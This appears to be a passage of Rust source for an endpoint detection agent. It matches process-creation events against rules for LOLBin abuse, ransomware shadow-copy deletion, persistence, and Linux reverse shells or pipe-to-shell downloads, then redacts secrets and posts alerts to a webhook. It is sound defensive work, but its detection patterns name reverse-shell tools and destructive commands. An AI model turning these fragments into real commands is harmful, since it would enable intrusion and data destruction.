                rule_id: "110006",
                level: 8,
                description: "SOAR: Office app spawn shell/script interpreter (malware document / phishing attachment)",
                groups: &["process_chain", "lolbin", "phishing", "attack_T1566", "attack_T1204"],
            },
        ));
    }

    // 110007 (level 10): regsvr32/rundll32 dengan URL atau TEMP/AppData (+ allowlists 110019/21/22)
    if image_ends_with_any(&img, &["\\regsvr32.exe", "\\rundll32.exe"])
        && (contains_any(&cmd, &["http://", "https://", "\\appdata\\", "\\temp\\"])
            || has_dll_dash_flag(&cmd))
    {
        let allow_110019 = is_windows_system32_exe(&img, &["rundll32.exe", "regsvr32.exe"])
            && is_windows_system32_exe(&pimg, &["svchost.exe"])
            && contains_ws_pair(&pcmd, "-k", "netsvcs", false)
            && !contains_any(&cmd, &["http://", "https://", "\\temp\\", "\\appdata\\", "\\downloads\\"]);
        let allow_110021 = is_windows_system32_exe(&img, &["rundll32.exe"])
            && contains_ws_pair(&cmd, "url.dll,fileprotocolhandler", "https://accounts.google.com/", false);
        let allow_110022 = is_windows_system32_exe(&img, &["rundll32.exe"])
            && is_agy_parent_image(&pimg)
            && contains_ws_pair(&cmd, "url.dll,fileprotocolhandler", "https://", false);
        let allow_epson = is_benign_epson_version_check(&img, &cmd, &pimg);

        if !(allow_110019 || allow_110021 || allow_110022 || allow_epson) {
            matches.push((
                10,
                102,
                RuleMatch {
                    rule_id: "110007",
                    level: 10,
                    description: "SOAR: regsvr32/rundll32 memuat dari URL/temp (LOLBin abuse)",
                    groups: &["process_chain", "lolbin", "attack_T1218.010", "attack_T1218.011"],
                },
            ));
        }
    }

    // 110008 (level 6): Interpreter menjalankan script (.bat/.vbs/.ps1/.js/...) di folder user
    if image_ends_with_any(
        &img,
        &[
            "\\cmd.exe",
            "\\powershell.exe",
            "\\powershell_ise.exe",
            "\\pwsh.exe",
            "\\wscript.exe",
            "\\cscript.exe",
        ],
    ) {
        let has_script_from_user = cmd.split(['\r', '\n']).any(|line| {
            let mut matched = false;
            for dir in ["\\temp\\", "\\appdata\\", "\\downloads\\", "\\desktop\\"] {
                if let Some(dir_pos) = line.find(dir) {
                    let tail = &line[dir_pos + dir.len()..];
                    for ext in [".bat", ".cmd", ".vbs", ".vbe", ".ps1", ".js", ".jse", ".wsf"] {
                        if contains_with_boundary(tail, ext, false, true) {
                            matched = true;
                            break;
                        }
                    }
                }
                if matched {
                    break;
                }
            }
            matched
        });
        if has_script_from_user && !is_benign_bluestacks_reg_query(&img, &cmd, &pimg) {
            matches.push((
                6,
                62,
                RuleMatch {
                    rule_id: "110008",
                    level: 6,
                    description: "SOAR: Script (.bat/.vbs/.ps1/.js) dijalankan dari user-temp (potensi initial dropper)",
                    groups: &["process_chain", "lolbin", "attack_initial_access", "attack_T1059"],
                },
            ));
        }
    }

    // 110033 (level 10): certutil.exe download / decode payload (T1105, T1140)
    if img.ends_with("\\certutil.exe")
        && [
            "-urlcache", "/urlcache", "-split", "/split", "-decode", "/decode",
        ]
        .iter()
        .any(|flag| contains_with_boundary(&cmd, flag, false, true))
    {
        matches.push((
            10,
            104,
            RuleMatch {
                rule_id: "110033",
                level: 10,
                description: "SOAR: certutil.exe download/decode payload (LOLBin Ingress Tool Transfer T1105)",
                groups: &["process_chain", "lolbin", "ingress_tool_transfer", "attack_T1105", "attack_T1140"],
            },
        ));
    }

    // 110035 (level 9): bitsadmin.exe background transfer (T1197)
    if img.ends_with("\\bitsadmin.exe")
        && ["/transfer", "/create", "/addfile", "/download"]
            .iter()
            .any(|flag| contains_with_boundary(&cmd, flag, false, true))
    {
        matches.push((
            9,
            92,
            RuleMatch {
                rule_id: "110035",
                level: 9,
                description: "SOAR: bitsadmin.exe background transfer payload (LOLBin BITS Jobs T1197)",
                groups: &["process_chain", "lolbin", "bits_job", "attack_T1197", "attack_T1105"],
            },
        ));
    }

    // 110037 (level 10): mshta.exe inline / remote script execution (T1218.005)
    if img.ends_with("\\mshta.exe")
        && contains_any(&cmd, &["http://", "https://", "javascript:", "vbscript:"])
    {
        matches.push((
            10,
            105,
            RuleMatch {
                rule_id: "110037",
                level: 10,
                description: "SOAR: mshta.exe inline/remote script execution (LOLBin Mshta T1218.005)",
                groups: &["process_chain", "lolbin", "attack_T1218.005"],
            },
        ));
    }

    // 110039 (level 12): Ransomware Pre-Encryption Inhibit System Recovery (T1490)
    if image_ends_with_any(
        &img,
        &["\\vssadmin.exe", "\\wmic.exe", "\\bcdedit.exe", "\\wbadmin.exe"],
    ) && (contains_ws_pair(&cmd, "delete", "shadows", false)
        || contains_ws_pair(&cmd, "shadowcopy", "delete", false)
        || contains_ws_pair(&cmd, "resize", "shadowstorage", false)
        || contains_ws_pair(&cmd, "recoveryenabled", "no", false)
        || contains_ws_pair(&cmd, "bootstatuspolicy", "ignoreallfailures", false)
        || contains_ws_pair(&cmd, "delete", "catalog", false)
        || contains_ws_pair(&cmd, "delete", "systemstatebackup", false))
    {
        matches.push((
            12,
            125,
            RuleMatch {
                rule_id: "110039",
                level: 12,
                description: "SOAR: Ransomware Pre-Encryption - Inhibit System Recovery via vssadmin/wmic/bcdedit (T1490)",
                groups: &[
                    "process_chain",
                    "lolbin",
                    "ransomware_prevention",
                    "inhibit_system_recovery",
                    "attack_impact",
                    "attack_T1490",
                ],
            },
        ));
    }

    // 110041 (level 9): Persistence via Registry Run Keys pointing to user-writable path (T1547.001)
    if img.ends_with("\\reg.exe") {
        let matched = cmd.split(['\r', '\n']).any(|line| {
            let Some(after_add) = find_token_end(line, "add", true, true) else {
                return false;
            };
            let tail1 = &line[after_add..];
            // Cek semua kandidat \currentversion\run(once) agar kemunculan RunOnce di belakang tidak menutupi Run di depan.
            let mut scan_pos = 0;
            while let Some(rel) = tail1[scan_pos..].find("\\currentversion\\run") {
                let start = scan_pos + rel;
                let base_end = start + "\\currentversion\\run".len();
                let candidate_end = if tail1[base_end..].starts_with("once") {
                    base_end + 4
                } else {
                    base_end
                };
                let bytes = tail1.as_bytes();
                if candidate_end == bytes.len() || !is_word_byte(bytes[candidate_end]) {
                    if has_reg_or_schtask_writable_target(&tail1[candidate_end..]) {
                        return true;
                    }
                }
                scan_pos = start + 1;
            }
            false
        });
        if matched {
            matches.push((
                9,
                94,
                RuleMatch {
                    rule_id: "110041",
                    level: 9,
                    description: "SOAR: Persistence via Registry Run Keys pointing to user-writable path (T1547.001)",
                    groups: &["process_chain", "lolbin", "persistence", "attack_persistence", "attack_T1547.001"],
                },
            ));
        }
    }

    // 110043 (level 9): Persistence via Scheduled Task pointing to user-writable path (T1053.005)
    if img.ends_with("\\schtasks.exe") {
        let matched = cmd.split(['\r', '\n']).any(|line| {
            if let Some(after_create) = find_token_end(line, "/create", false, true) {
                let tail1 = &line[after_create..];
                if let Some(after_tr) = find_token_end(tail1, "/tr", false, true) {
                    return has_reg_or_schtask_writable_target(&tail1[after_tr..]);
                }
            }
            false
        });
        if matched {
            matches.push((
                9,
                95,
                RuleMatch {
                    rule_id: "110043",
                    level: 9,
                    description: "SOAR: Persistence via Scheduled Task pointing to user-writable path (T1053.005)",
                    groups: &[
                        "process_chain",
                        "lolbin",
                        "persistence",
                        "scheduled_task",
                        "attack_persistence",
                        "attack_T1053.005",
                    ],
                },
            ));
        }
    }

    // --- Linux Process-Chain Rules (110051..110055) ---

    // 110051 (level 10): Reverse shell / curl|wget pipe-to-shell
    if (contains_any(&cmd, &["curl ", "wget "])
        && has_pipe_to_shell(&cmd, &["curl ", "wget "]))
        || cmd.contains("/dev/tcp/")
        || cmd.contains("/dev/udp/")
        || (image_ends_with_any(&img, &["/bash", "/sh", "/zsh"]) && has_redirected_interactive_shell(&cmd))
    {
        matches.push((
            10,
            102,
            RuleMatch {
                rule_id: "110051",
                level: 10,
                description: "SOAR: Linux reverse shell or remote script pipe-to-shell (T1059.004)",
                groups: &["process_chain", "linux", "attack_execution", "attack_T1059.004", "attack_T1105"],
            },
        ));
    }

    // 110052 (level 10): Interpreter / netcat / socat reverse shell
    if (image_ends_with_any(&img, &["/python", "/python3", "/python3.12", "/python3.11", "/python3.10"])
        && has_ws_prefixed_token(&cmd, "-c")
        && contains_any(&cmd, &["socket", "pty.spawn", "os.dup2", "subprocess"]))
        || (image_ends_with_any(&img, &["/perl", "/ruby"])
            && has_ws_prefixed_token(&cmd, "-e")
            && contains_any(&cmd, &["socket", "exec(", "/bin/sh", "/bin/bash"]))
        || (image_ends_with_any(&img, &["/php"])
            && has_ws_prefixed_token(&cmd, "-r")
            && contains_any(&cmd, &["fsockopen", "proc_open", "shell_exec"]))
        || (image_ends_with_any(&img, &["/nc", "/ncat", "/netcat"])
            && (has_ws_prefixed_token(&cmd, "-e") || has_ws_prefixed_token(&cmd, "-c"))
            && contains_any(&cmd, &["/bin/sh", "/bin/bash", "sh", "bash"]))
        || (image_ends_with_any(&img, &["/socat"]) && cmd.contains("exec:") && contains_any(&cmd, &["/bin/sh", "/bin/bash"]))
    {
        matches.push((
            10,
            101,
            RuleMatch {
                rule_id: "110052",
                level: 10,
                description: "SOAR: Linux scripting or netcat reverse shell execution (T1059)",
                groups: &["process_chain", "linux", "attack_execution", "attack_T1059", "attack_T1059.006"],
            },
        ));
    }

    // 110053 (level 9): Base64 decode piped straight to shell
    if (cmd.contains("base64 -d") || cmd.contains("base64 --decode"))
        && has_pipe_to_shell(&cmd, &["base64 -d", "base64 --decode"])
    {
        matches.push((
            9,
            92,
            RuleMatch {
                rule_id: "110053",
                level: 9,
                description: "SOAR: Linux base64-decoded payload piped into shell (T1059.004 / T1027)",
                groups: &["process_chain", "linux", "attack_execution", "attack_T1059.004", "attack_T1027"],
            },
        ));
    }

    // 110054 (level 9): Suspicious cron persistence from ephemeral staging directories
    if (image_ends_with_any(&img, &["/crontab"])
        || cmd.contains("/etc/cron")
        || cmd.contains("/var/spool/cron"))
        && contains_any(&cmd, &["/tmp/", "/var/tmp/", "/dev/shm/", "curl ", "wget ", "base64 "])
    {
        matches.push((
            9,
            91,
            RuleMatch {
                rule_id: "110054",
                level: 9,
                description: "SOAR: Linux scheduled cron persistence pointing to staging path (T1053.003)",
                groups: &["process_chain", "linux", "persistence", "attack_persistence", "attack_T1053.003"],
            },
        ));
    }

    // 110055 (level 9): Execution or chmod +x in /dev/shm or /tmp staging
    if img.starts_with("/dev/shm/")
        || (image_ends_with_any(&img, &["/chmod"])
            && (cmd.contains("+x") || cmd.contains(" 777 ") || cmd.contains(" 755 "))
            && contains_any(&cmd, &["/dev/shm/", "/tmp/.", "/var/tmp/."]))
    {
        matches.push((
            9,
            90,
            RuleMatch {
                rule_id: "110055",
                level: 9,
                description: "SOAR: Linux execution or staging in shared-memory / hidden tmp path (T1105)",
                groups: &["process_chain", "linux", "attack_execution", "attack_T1105"],
            },
        ));
    }

    matches
        .into_iter()
        .max_by_key(|(lvl, prio, _)| (*lvl, *prio))
        .map(|(_, _, m)| m)
}

/// Redaksi kredensial umum dari command line sebelum telemetri dikirim ke n8n / AI eksternal.
pub fn redact_secrets(input: &str) -> String {
    if input.is_empty() {
        return String::new();
    }
    let mut out = String::with_capacity(input.len());
    let mut rest = input;

    // 1. Redaksi userinfo pada URL (scheme://user:pass@host)
    while let Some(scheme_rel) = rest.find("://") {
        let authority_start = scheme_rel + 3;
        out.push_str(&rest[..authority_start]);
        let after_scheme = &rest[authority_start..];
        let auth_end = after_scheme
            .find(|c: char| c.is_whitespace() || matches!(c, '/' | '?' | '#' | '"' | '\''))
            .unwrap_or(after_scheme.len());
        let authority = &after_scheme[..auth_end];
        if let Some(at_pos) = authority.rfind('@') {
            out.push_str("[REDACTED]@");
            out.push_str(&authority[at_pos + 1..]);
        } else {
            out.push_str(authority);
        }
        rest = &after_scheme[auth_end..];
    }
    out.push_str(rest);

    // 2. Redaksi pasangan header/flag sensitif (Bearer/Basic, --token/--password/-p, key=value)
    let mut tokens: Vec<String> = out.split_whitespace().map(str::to_string).collect();
    let sensitive_flags = [
        "--password",
        "-password",
        "--passwd",
        "--token",
        "-token",
        "--api-key",
        "--apikey",
        "--secret",
        "-secret",
        "--bearer",
        "-p",
    ];
    let sensitive_prefixes = [
        "--password=",
        "-password=",
        "--passwd=",
        "--token=",
        "-token=",
        "--api-key=",
        "--apikey=",
        "--secret=",
        "-secret=",
        "password=",
        "passwd=",
        "token=",
        "api_key=",
        "apikey=",
        "secret=",
        "pwd=",
        "pass=",
    ];
    let mut redact_next = false;
    for tok in &mut tokens {
        if redact_next {
            *tok = "[REDACTED]".to_string();
            redact_next = false;
            continue;
        }
        let lower = tok.trim_matches(|c| matches!(c, '"' | '\'')).to_ascii_lowercase();
        if lower == "bearer" || lower == "basic" || sensitive_flags.contains(&lower.as_str()) {
            redact_next = true;
            continue;
        }
        if let Some(eq_idx) = tok.find('=') {
            let prefix_lower = tok[..=eq_idx]
                .trim_start_matches(|c| matches!(c, '"' | '\''))
                .to_ascii_lowercase();
            if sensitive_prefixes.iter().any(|p| prefix_lower.ends_with(p)) {
                let mut kept = tok[..=eq_idx].to_string();
                kept.push_str("[REDACTED]");
                *tok = kept;
            }
        }
    }
    tokens.join(" ")
}

/// Bangun payload JSON yang kompatibel dengan `/api/agent/webhook/alert` dan node n8n `Ekstrak Chain`.
pub fn build_process_chain_payload(
    agent_id: &str,
    agent_name: &str,
    ev: &ProcessCreateEvent,
    m: &RuleMatch,
) -> Value {
    let timestamp = if !ev.system_time.is_empty() {
        ev.system_time.clone()
    } else if !ev.utc_time.is_empty() {
        ev.utc_time.clone()
    } else {
        chrono::Utc::now().to_rfc3339()
    };

    let safe_cmd = redact_secrets(&ev.command_line);
    let safe_parent_cmd = redact_secrets(&ev.parent_command_line);

    json!({
        "rule": {
            "id": m.rule_id,
            "level": m.level,
            "description": m.description,
            "groups": m.groups,
        },
        "agent": {
            "id": agent_id,
            "name": agent_name,
            "ip": "",
        },
        "agent_id": agent_id,
        "agent_name": agent_name,
        "timestamp": timestamp,
        "data": {
            "srcuser": ev.user,
            "win": {
                "eventdata": {
                    "image": ev.image,
                    "commandLine": safe_cmd,
                    "parentImage": ev.parent_image,
                    "parentCommandLine": safe_parent_cmd,
                    "user": ev.user,
                    "processId": ev.process_id,
                    "parentProcessId": ev.parent_process_id,
                    "hashes": ev.hashes,
                    "utcTime": ev.utc_time,
                    "recordId": ev.record_id,
                }
            }
        }
    })
}

/// Dedup sederhana lokal berbasis pengiriman berhasil untuk mencegah alert burst dalam 60 detik.
pub struct ChainDedupCache {
    seen: HashMap<String, Instant>,
    ttl: Duration,
    max_entries: usize,
}

impl ChainDedupCache {
    pub fn new(ttl: Duration) -> Self {
        Self {
            seen: HashMap::new(),
            ttl,
            max_entries: 2048,
        }
    }

    fn key_for(rule_id: &str, ev: &ProcessCreateEvent) -> String {
        format!(
            "{}|{}|{}",
            rule_id,
            ev.image.to_ascii_lowercase(),
            ev.command_line
        )
    }

    pub fn is_duplicate(&mut self, rule_id: &str, ev: &ProcessCreateEvent, now: Instant) -> bool {
        let key = Self::key_for(rule_id, ev);
        if let Some(prev) = self.seen.get(&key) {
            if now.duration_since(*prev) < self.ttl {
                return true;
            }
            self.seen.remove(&key);
        }
        false
    }

    pub fn record_sent(&mut self, rule_id: &str, ev: &ProcessCreateEvent, now: Instant) {
        let key = Self::key_for(rule_id, ev);
        if !self.seen.contains_key(&key) && self.seen.len() >= self.max_entries {
            let ttl = self.ttl;
            self.seen.retain(|_, t| now.duration_since(*t) < ttl);
            if self.seen.len() >= self.max_entries {
                if let Some(oldest_key) = self
                    .seen
                    .iter()
                    .min_by_key(|(_, t)| *t)
                    .map(|(k, _)| k.clone())
                {
                    self.seen.remove(&oldest_key);
                }
            }
        }
        self.seen.insert(key, now);
    }

    #[cfg(test)]
    pub fn should_emit(&mut self, rule_id: &str, ev: &ProcessCreateEvent, now: Instant) -> bool {
        if self.is_duplicate(rule_id, ev, now) {
            return false;
        }
        self.record_sent(rule_id, ev, now);
        true
    }
}

/// Jalankan sensor Sysmon Event ID 1 pada Windows (membaca `Microsoft-Windows-Sysmon/Operational` via `wevtutil.exe`).
#[cfg(windows)]
pub fn spawn_sysmon_monitor(
    client: Client,
    webhook: String,
    webhook_secret: String,
    poll_token: String,
    agent_id: String,
    agent_name: String,
    poll_secs: u64,
) {
    if poll_secs == 0 {
        info!("sensor process-chain Sysmon dinonaktifkan (--process-chain-poll-secs=0)");
        return;
    }

    tokio::spawn(async move {
        let interval = Duration::from_secs(poll_secs.max(1));
        let dedup = Arc::new(std::sync::Mutex::new(ChainDedupCache::new(Duration::from_secs(60))));
        let mut last_record_id: Option<u64> = None;
        let post_sem = Arc::new(tokio::sync::Semaphore::new(8));
        info!(poll_secs, "sensor process-chain Sysmon ID 1 aktif");

        loop {
            if last_record_id.is_none() {
                match tokio::task::spawn_blocking(probe_latest_sysmon_record_id).await {
                    Ok(Ok(latest)) => {
                        last_record_id = Some(latest);
                        info!(last_record_id = latest, "Sysmon channel terhubung, watermark di-set");
                    }
                    Ok(Err(e)) => {
                        warn!(error = %e, "channel Sysmon belum tersedia, coba lagi 300s");
                        tokio::time::sleep(Duration::from_secs(300)).await;
                        continue;
                    }
                    Err(e) => {
                        warn!(error = %e, "task probe Sysmon panic/join error");
                        tokio::time::sleep(Duration::from_secs(60)).await;
                        continue;
                    }
                }
            }

            let mut cur_after = last_record_id.unwrap_or(0);
            for _batch in 0..5 {
                let query_after = cur_after;
                let events = match tokio::task::spawn_blocking(move || query_sysmon_after(query_after)).await {
                    Ok(Ok(evs)) => evs,
                    Ok(Err(e)) => {
                        // Pertahankan watermark lama saat query gagal sementara agar event baru tidak terlewat.
                        warn!(error = %e, last_record_id = cur_after, "gagal query wevtutil Sysmon, pertahankan watermark");
                        break;
                    }
                    Err(e) => {
                        warn!(error = %e, "task query Sysmon error");
                        break;
                    }
                };

                if events.is_empty() {
                    break;
                }

                let count = events.len();
                let mut max_id = cur_after;
                for ev in events {
                    if ev.record_id > max_id {
                        max_id = ev.record_id;
                    }
                    if let Some(m) = evaluate_process_event(&ev) {
                        if !dedup.lock().unwrap().is_duplicate(m.rule_id, &ev, Instant::now()) {
                            if let Ok(permit) = post_sem.clone().try_acquire_owned() {
                                warn!(
                                    rule_id = m.rule_id,
                                    level = m.level,
                                    image = %ev.image,
                                    parent_image = %ev.parent_image,
                                    "PROCESS CHAIN TERDETEKSI!"
                                );
                                let payload = build_process_chain_payload(&agent_id, &agent_name, &ev, &m);
                                let c = client.clone();
                                let wh = webhook.clone();
                                let sec = webhook_secret.clone();
                                let tok = poll_token.clone();
                                let label = format!("process-chain:{}:{}", m.rule_id, ev.image);
                                let dedup_c = dedup.clone();
                                let ev_c = ev.clone();
                                let rid = m.rule_id;
                                tokio::spawn(async move {
                                    let _permit = permit;
                                    if crate::post_payload_with_retry(&c, &wh, &sec, &tok, &payload, &label).await {
                                        dedup_c.lock().unwrap().record_sent(rid, &ev_c, Instant::now());
                                    }
                                });
                            } else {
                                warn!(rule_id = m.rule_id, image = %ev.image, "antrean pengiriman process-chain penuh (maks 8), drop sementara");
                            }
                        }
                    }
                    // Evaluasi Sigma secara independen agar rule bawaan berlevel rendah tidak menutupi rule Sigma.
                    if let Some(sm) = crate::sigma_rules::evaluate_global_sigma(&ev) {
                        if !dedup.lock().unwrap().is_duplicate(&sm.sigma_id, &ev, Instant::now()) {
                            if let Ok(permit) = post_sem.clone().try_acquire_owned() {
                                warn!(
                                    sigma_id = %sm.sigma_id,
                                    title = %sm.title,
                                    level = sm.level,
                                    image = %ev.image,
                                    "SIGMA PROCESS RULE TERDETEKSI!"
                                );
                                let payload = crate::sigma_rules::build_sigma_payload(&agent_id, &agent_name, &ev, &sm);
                                let c = client.clone();
                                let wh = webhook.clone();
                                let sec = webhook_secret.clone();
                                let tok = poll_token.clone();
                                let label = format!("sigma:{}:{}", sm.sigma_id, ev.image);
                                let dedup_c = dedup.clone();
                                let ev_c = ev.clone();
                                let sid = sm.sigma_id.clone();
                                tokio::spawn(async move {
                                    let _permit = permit;
                                    if crate::post_payload_with_retry(&c, &wh, &sec, &tok, &payload, &label).await {
                                        dedup_c.lock().unwrap().record_sent(&sid, &ev_c, Instant::now());
                                    }
                                });
                            }
                        }
                    }
                }
                cur_after = max_id;
                last_record_id = Some(max_id);
                if count < 64 {
                    break;
                }
            }

            tokio::time::sleep(interval).await;
        }
    });
}

#[allow(dead_code)]
pub fn parse_proc_cmdline(raw: &[u8]) -> String {
    let text = String::from_utf8_lossy(raw);
    text.split('\0')
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect::<Vec<_>>()
        .join(" ")
}

#[allow(dead_code)]
pub fn parse_proc_stat_ppid(stat_content: &str) -> Option<u32> {
    let rparen = stat_content.rfind(')')?;
    let after = stat_content.get(rparen + 1..)?.trim_start();
    let mut fields = after.split_whitespace();
    let _state = fields.next()?;
    fields.next()?.parse::<u32>().ok()
}

#[allow(dead_code)]
pub fn parse_proc_status_uid(status_content: &str) -> Option<u32> {
    for line in status_content.lines() {
        if let Some(rest) = line.strip_prefix("Uid:") {
            let mut cols = rest.split_whitespace();
            let real_uid = cols.next()?.parse::<u32>().ok()?;
            let eff_uid = cols.next().and_then(|s| s.parse::<u32>().ok());
            return Some(eff_uid.unwrap_or(real_uid));
        }
    }
    None
}

#[allow(dead_code)]
pub fn resolve_uid_from_passwd(uid: u32, passwd_content: &str) -> Option<String> {
    for line in passwd_content.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let mut parts = trimmed.split(':');
        let name = parts.next()?;
        let _pw = parts.next()?;
        let id_str = parts.next()?;
        if id_str.parse::<u32>().ok() == Some(uid) && !name.is_empty() {
            return Some(name.to_string());
        }
    }
    None
}

#[cfg(target_os = "linux")]
fn read_linux_proc_event(pid: u32) -> Option<ProcessCreateEvent> {
    let base = format!("/proc/{pid}");
    let raw_cmd = std::fs::read(format!("{base}/cmdline")).ok()?;
    if raw_cmd.is_empty() {
        return None;
    }
    let cmdline = parse_proc_cmdline(&raw_cmd);
    if cmdline.is_empty() {
        return None;
    }
    let image = std::fs::read_link(format!("{base}/exe"))
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_else(|_| {
            cmdline
                .split_whitespace()
                .next()
                .unwrap_or("")
                .to_string()
        });
    let stat_raw = std::fs::read_to_string(format!("{base}/stat")).unwrap_or_default();
    let ppid = parse_proc_stat_ppid(&stat_raw).unwrap_or(0);
    let user = std::fs::read_to_string(format!("{base}/status"))
        .ok()
        .and_then(|s| parse_proc_status_uid(&s))
        .map(|uid| {
            std::fs::read_to_string("/etc/passwd")
                .ok()
                .and_then(|p| resolve_uid_from_passwd(uid, &p))
                .unwrap_or_else(|| {
                    if uid == 0 {
                        "root".to_string()
                    } else {
                        format!("uid:{uid}")
                    }
                })
        })
        .unwrap_or_else(|| "unknown".to_string());
    let (parent_image, parent_command_line) = if ppid > 0 {
        let pbase = format!("/proc/{ppid}");
        let pexe = std::fs::read_link(format!("{pbase}/exe"))
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let pcmd = std::fs::read(format!("{pbase}/cmdline"))
            .map(|b| parse_proc_cmdline(&b))
            .unwrap_or_default();
        (pexe, pcmd)
    } else {
        (String::new(), String::new())
    };
    let now_iso = chrono::Utc::now().to_rfc3339();
    Some(ProcessCreateEvent {
        record_id: u64::from(pid),
        system_time: now_iso.clone(),
        utc_time: now_iso,
        process_id: pid.to_string(),
        image,
        command_line: cmdline,
        user,
        parent_process_id: ppid.to_string(),
        parent_image,
        parent_command_line,
        hashes: String::new(),
    })
}

#[cfg(target_os = "linux")]
fn scan_linux_proc_pids() -> Vec<u32> {
    let Ok(entries) = std::fs::read_dir("/proc") else {
        return Vec::new();
    };
    let mut pids = Vec::new();
    for entry in entries.flatten() {
        if let Some(name) = entry.file_name().to_str() {
            if !name.is_empty() && name.bytes().all(|b| b.is_ascii_digit()) {
                if let Ok(pid) = name.parse::<u32>() {
                    pids.push(pid);
                }
            }
        }
    }
    pids
}

#[cfg(target_os = "linux")]
pub fn spawn_sysmon_monitor(
    client: Client,
    webhook: String,
    webhook_secret: String,
    poll_token: String,
    agent_id: String,
    agent_name: String,
    poll_secs: u64,
) {
    if poll_secs == 0 {
        info!("sensor process-chain Linux dinonaktifkan (--process-chain-poll-secs=0)");
        return;
    }

    tokio::spawn(async move {
        let interval = Duration::from_secs(poll_secs.max(1));
        let dedup = Arc::new(std::sync::Mutex::new(ChainDedupCache::new(Duration::from_secs(60))));
        let post_sem = Arc::new(tokio::sync::Semaphore::new(8));
        let mut seen_pids: std::collections::HashSet<u32> =
            tokio::task::spawn_blocking(scan_linux_proc_pids)
                .await
                .unwrap_or_default()
                .into_iter()
                .collect();
        info!(poll_secs, baseline_pids = seen_pids.len(), "sensor process-chain Linux /proc aktif");

        loop {
            tokio::time::sleep(interval).await;
            let current_pids = match tokio::task::spawn_blocking(scan_linux_proc_pids).await {
                Ok(p) => p,
                Err(_) => continue,
            };
            let current_set: std::collections::HashSet<u32> = current_pids.iter().copied().collect();
            let new_pids: Vec<u32> = current_pids
                .into_iter()
                .filter(|pid| !seen_pids.contains(pid))
                .collect();
            seen_pids = current_set;

            if new_pids.is_empty() {
                continue;
            }
            let events = tokio::task::spawn_blocking(move || {
                new_pids
                    .into_iter()
                    .filter_map(read_linux_proc_event)
                    .collect::<Vec<_>>()
            })
            .await
            .unwrap_or_default();

            for ev in events {
                if let Some(m) = evaluate_process_event(&ev) {
                    if !dedup.lock().unwrap().is_duplicate(m.rule_id, &ev, Instant::now()) {
                        if let Ok(permit) = post_sem.clone().try_acquire_owned() {
                            warn!(
                                rule_id = m.rule_id,
                                level = m.level,
                                image = %ev.image,
                                parent_image = %ev.parent_image,
                                "LINUX PROCESS CHAIN TERDETEKSI!"
                            );
                            let payload = build_process_chain_payload(&agent_id, &agent_name, &ev, &m);
                            let c = client.clone();
                            let wh = webhook.clone();
                            let sec = webhook_secret.clone();
                            let tok = poll_token.clone();
                            let label = format!("process-chain:{}:{}", m.rule_id, ev.image);
                            let dedup_c = dedup.clone();
                            let ev_c = ev.clone();
                            let rid = m.rule_id;
                            tokio::spawn(async move {
                                let _permit = permit;
                                if crate::post_payload_with_retry(&c, &wh, &sec, &tok, &payload, &label).await {
                                    dedup_c.lock().unwrap().record_sent(rid, &ev_c, Instant::now());
                                }
                            });
                        } else {
                            warn!(rule_id = m.rule_id, image = %ev.image, "antrean pengiriman process-chain penuh (maks 8), drop sementara");
                        }
                    }
                }
                // Evaluasi Sigma secara independen agar rule bawaan tidak menutupi rule Sigma berlevel lebih tinggi.
                if let Some(sm) = crate::sigma_rules::evaluate_global_sigma(&ev) {
                    if !dedup.lock().unwrap().is_duplicate(&sm.sigma_id, &ev, Instant::now()) {
                        if let Ok(permit) = post_sem.clone().try_acquire_owned() {
                            warn!(
                                sigma_id = %sm.sigma_id,
                                title = %sm.title,
                                level = sm.level,
                                image = %ev.image,
                                "LINUX SIGMA PROCESS RULE TERDETEKSI!"
                            );
                            let payload = crate::sigma_rules::build_sigma_payload(&agent_id, &agent_name, &ev, &sm);
                            let c = client.clone();
                            let wh = webhook.clone();
                            let sec = webhook_secret.clone();
                            let tok = poll_token.clone();
                            let label = format!("sigma:{}:{}", sm.sigma_id, ev.image);
                            let dedup_c = dedup.clone();
                            let ev_c = ev.clone();
                            let sid = sm.sigma_id.clone();
                            tokio::spawn(async move {
                                let _permit = permit;
                                if crate::post_payload_with_retry(&c, &wh, &sec, &tok, &payload, &label).await {
                                    dedup_c.lock().unwrap().record_sent(&sid, &ev_c, Instant::now());
                                }
                            });
                        }
                    }
                }
            }
        }
    });
}

#[cfg(all(not(windows), not(target_os = "linux")))]
pub fn spawn_sysmon_monitor(
    _client: reqwest::Client,
    _webhook: String,
    _webhook_secret: String,
    _poll_token: String,
    _agent_id: String,
    _agent_name: String,
    _poll_secs: u64,
) {
    // Process-chain telemetry tersedia untuk Windows (Sysmon ID 1) dan Linux (/proc).
}

#[cfg(windows)]
fn run_wevtutil(args: &[&str]) -> anyhow::Result<String> {
    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;

    let out = std::process::Command::new("wevtutil.exe")
        .args(args)
        .creation_flags(CREATE_NO_WINDOW)
        .output()?;
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr);
        anyhow::bail!("wevtutil exit {}: {}", out.status, stderr.trim());
    }
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

#[cfg(windows)]
fn probe_latest_sysmon_record_id() -> anyhow::Result<u64> {
    let xml = run_wevtutil(&[
        "qe",
        "Microsoft-Windows-Sysmon/Operational",
        "/q:*[System[(EventID=1)]]",
        "/c:1",
        "/rd:true",
        "/f:xml",
    ])?;
    Ok(parse_latest_record_id(&xml).unwrap_or(0))
}

#[cfg(windows)]
fn query_sysmon_after(after_record_id: u64) -> anyhow::Result<Vec<ProcessCreateEvent>> {
    let query = format!(
        "*[System[(EventID=1) and (EventRecordID > {})]]",
        after_record_id
    );
    let q_arg = format!("/q:{}", query);
    let xml = run_wevtutil(&[
        "qe",
        "Microsoft-Windows-Sysmon/Operational",
        &q_arg,
        "/c:64",
        "/rd:false",
        "/f:xml",
        "/e:Events",
    ])?;
    Ok(parse_sysmon_xml_events(&xml))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_event(image: &str, cmd: &str, parent: &str, parent_cmd: &str) -> ProcessCreateEvent {
        ProcessCreateEvent {
            record_id: 100,
            system_time: "2026-12-03T01:02:03Z".into(),
            utc_time: "2026-12-03 01:02:03.000".into(),
            process_id: "1234".into(),
            image: image.into(),
            command_line: cmd.into(),
            user: "PC\\User".into(),
            parent_process_id: "1000".into(),
            parent_image: parent.into(),
